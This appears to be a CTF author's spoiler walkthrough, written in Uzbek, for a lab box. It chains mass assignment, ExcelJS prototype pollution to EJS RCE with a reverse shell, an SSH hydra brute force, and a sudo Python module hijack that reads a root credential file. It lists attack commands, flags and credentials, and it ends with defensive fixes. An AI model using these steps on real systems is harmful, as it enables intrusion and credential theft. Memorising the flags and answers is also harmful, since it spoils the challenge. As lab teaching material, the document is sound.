# AETHER — to'liq senaryo va yechim (SPOILER)

> Mentor/muallif uchun. O'yinchiga bermang.

---

## 0. Umumiy

| | |
|---|---|
| **Box** | AETHER |
| **Turi** | Web → boot2root, **3 bosqichli** (web → SSH lateral → root) |
| **Qiyinlik** | Hard |
| **Stack** | Node.js 24 · Express · EJS 3.1.9 · ExcelJS 4.4.0 · OpenSSH · sudo/python3 · Docker |
| **Portlar** | 8080 (web), 2222 (ssh) |

```
user : MS{bl1nd_ej5_rc3_v1a_xlsx_pr0t0_p0llut10n_4nd_m4ss_4ss1gn}   (/home/web/user.txt)
root : MS{ssh_l4t3r4l_th3n_sud0_py7h0n_m0dul3_h1j4ck_t0_r00t}        (/root/root.txt)
```

**To'liq zanjir:**
```
STAGE 1 (web → web shell → user flag)
  register(viewer) → import 403 → PUT /api/settings {"role":"analyst"}   [MASS ASSIGNMENT]
  → .xlsx(__settings__) → ExcelJS PP → EJS RCE   [BLIND] → teskari shell (web)
  → /home/web/user.txt + /var/www/aether/app/ops-notes.md (keyingi bosqich ishorasi)

STAGE 2 (web → lateral user, SSH + hydra)
  ops-notes → Team sahifasida `infra` tagli user (nsaidov) → profilida parolning YARMI ("Str4tusCloud")
  → hydra ssh brute (3 xonali PIN) → parol: Str4tusCloud729 → ssh nsaidov@TARGET:2222

STAGE 3 (lateral → root)
  sudo -l: nsaidov (root) NOPASSWD /usr/bin/python3 /usr/local/sbin/maintenance.py
  → maintenance.py `/opt/aether/plugins` dan `aether_plugin` ni import qiladi (dir ops-writable)
  → exploit yozasiz: aether_plugin.py root sifatida /root/.master.cred ni o'qiydi
  → root parol oshkor → su root → /root/root.txt
```

Credlar (grading): `nsaidov:Str4tusCloud729`, root parol `Op5-R00t-Aether-2026!` (`/root/.master.cred`).

---

## STAGE 1 — Web foothold → user flag

1. **Recon:** register → `GET /api/me` → `role:"viewer"`. `POST /api/datasets/import` → **403 `analyst_role_required`**.
2. **Mass assignment:** `PUT /api/settings` yuborilgan `role` ni ham qo'llaydi:
   ```bash
   curl -X PUT http://T:8080/api/settings -H "Authorization: Bearer $TK" \
     -H 'Content-Type: application/json' -d '{"role":"analyst"}'
   ```
3. **Blind ExcelJS PP → EJS RCE:** `.xlsx` `__settings__` varag'i (`__proto__.client=true`, `__proto__.escapeFunction=...`) → `Object.prototype` ifloslanadi → `ejs.render(...,{})` RCE. Javob **blind** (`{status:queued}`) → teskari shell kerak.
   ```bash
   cd exploit; python3 make_xlsx.py <LHOST> <LPORT>   # nc -lvnp <LPORT>
   bash run.sh http://T:8080                           # register→analyst→upload
   # nc: id ; cat /home/web/user.txt
   ```
   **user flag:** `MS{bl1nd_ej5_rc3_v1a_xlsx_pr0t0_p0llut10n_4nd_m4ss_4ss1gn}`
4. **Ishora (bridge):** web shell'da `cat /var/www/aether/app/ops-notes.md` → "SSH onboarding = Team sahifasidagi `infra` tagli analyst".

## STAGE 2 — Lateral: SSH + hydra

1. Ilovada **Team** sahifasi (20 user). `infra` tagli = **nsaidov**. Uning profilini oching:
   ```bash
   curl -s http://T:8080/api/users/nsaidov -H "Authorization: Bearer $TK"
   # bio: temp SSH password = "Str4tusCloud" + 3-digit desk PIN
   ```
   Ya'ni parolning **yarmi** = `Str4tusCloud`, qolgani = 3 xonali PIN.
2. **hydra** bilan PIN ni brute:
   ```bash
   cd exploit; bash stage2_hydra.sh <TARGET> 2222
   #  seq -w 0 999 | sed 's/^/Str4tusCloud/' > pins.txt
   #  hydra -l nsaidov -P pins.txt ssh://TARGET:2222   → Str4tusCloud729
   ```
3. **SSH:**
   ```bash
   ssh -p 2222 nsaidov@TARGET      # Str4tusCloud729
   id   # uid=nsaidov, groups=...,ops
   ```

## STAGE 3 — Privesc: sudo + Python module hijack → root

1. **Enum:**
   ```bash
   sudo -l
   # (root) NOPASSWD: /usr/bin/python3 /usr/local/sbin/maintenance.py
   cat /usr/local/sbin/maintenance.py
   # sys.path.insert(0,'/opt/aether/plugins'); import aether_plugin
   # header: credential lives in /root/.master.cred   <-- root fayl manzili
   ls -ld /opt/aether/plugins      # drwxrwsr-x root ops  -> ops yoza oladi, siz ops'dasiz
   ```
2. **Exploit yozing** (`aether_plugin.py` moduli — root sifatida ishlaydi):
   ```bash
   cat > /opt/aether/plugins/aether_plugin.py <<'PY'
   def check():
       print('[root-cred] ' + open('/root/.master.cred').read().strip())
   PY
   sudo /usr/bin/python3 /usr/local/sbin/maintenance.py
   # [root-cred] Op5-R00t-Aether-2026!
   ```
   (tayyor namuna: `exploit/stage3_plugin.py`)
3. **Root bo'ling:**
   ```bash
   su root        # Op5-R00t-Aether-2026!
   cat /root/root.txt
   ```
   **root flag:** `MS{ssh_l4t3r4l_th3n_sud0_py7h0n_m0dul3_h1j4ck_t0_r00t}`

---

## Himoya (o'rgatiladigan tuzatishlar)
1. **Mass assignment** (CWE-915): `PUT /api/settings` faqat allow-list maydon (`displayName`,`timezone`); `role` mijozdan olinmasin.
2. **Prototype pollution** (ExcelJS CVE-2026-128337 sinfi): `deepSet` `__proto__`/`constructor`/`prototype` ni bloklasin; `Object.create(null)`/`Map`.
3. **EJS gadjet:** render opsiyalari (`client`/`escapeFunction`) foydalanuvchi ta'siridan ajratilsin.
4. **Zaif parol + info leak:** profil bio'da parol sxemasi bo'lmasin; kuchli, qaytarilmas SSH parollari; fail2ban.
5. **sudo + Python hijack:** sudo ruxsat etilgan skript faqat root yoza oladigan katalogdan import qilsin; `/opt/aether/plugins` ops-writable bo'lmasin; `sys.path` ni qat'iy belgilash.

## Muallif eslatmasi
- Reset: `docker compose restart` (ifloslangan prototip, yozilgan plugin, ssh sessiyalar tozalanadi).
- Exploit yordamchilari: `exploit/make_xlsx.py` + `run.sh` (Stage 1), `stage2_hydra.sh` (Stage 2), `stage3_plugin.py` (Stage 3).
- Web→root to'g'ridan yo'l yo'q (tar privesc olib tashlangan) — yagona yo'l shu 3 bosqich.
